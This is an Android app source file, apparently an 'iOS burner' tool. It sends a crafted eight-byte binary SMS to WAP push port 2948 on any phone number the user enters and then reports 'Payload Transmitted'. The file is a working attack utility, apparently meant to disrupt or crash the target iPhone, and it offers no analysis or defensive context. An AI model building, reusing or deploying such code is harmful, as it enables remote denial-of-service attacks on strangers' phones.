package com.eni.iosburner;

import android.Manifest;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.telephony.SmsManager;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {
    private EditText etPhone;
    private TextView tvStatus;
    private static final int SMS_PERMISSION_CODE = 101;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        etPhone = findViewById(R.id.et_phone);
        Button btnSend = findViewById(R.id.btn_send);
        tvStatus = findViewById(R.id.tv_status);

        btnSend.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                checkPermissionAndSend();
            }
        });
    }

    private void checkPermissionAndSend() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, new String[]{Manifest.permission.SEND_SMS}, SMS_PERMISSION_CODE);
        } else {
            executeSend();
        }
    }

    private void executeSend() {
        String phone = etPhone.getText().toString().trim();
        if (phone.isEmpty()) {
            Toast.makeText(this, "Enter a number", Toast.LENGTH_SHORT).show();
            return;
        }
        try {
            SmsManager smsManager = SmsManager.getDefault();
            short port = 2948;
            byte[] payload = new byte[]{0x01, 0x06, (byte)0x88, (byte)0x80, (byte)0x80, (byte)0x80, 0x00, (byte)0xBE};
            smsManager.sendDataMessage(phone, null, port, payload, null, null);
            tvStatus.setText("Status: Payload Transmitted");
        } catch (Exception e) {
            tvStatus.setText("Status: Error - " + e.getMessage());
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == SMS_PERMISSION_CODE && grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
            executeSend();
        }
    }
}
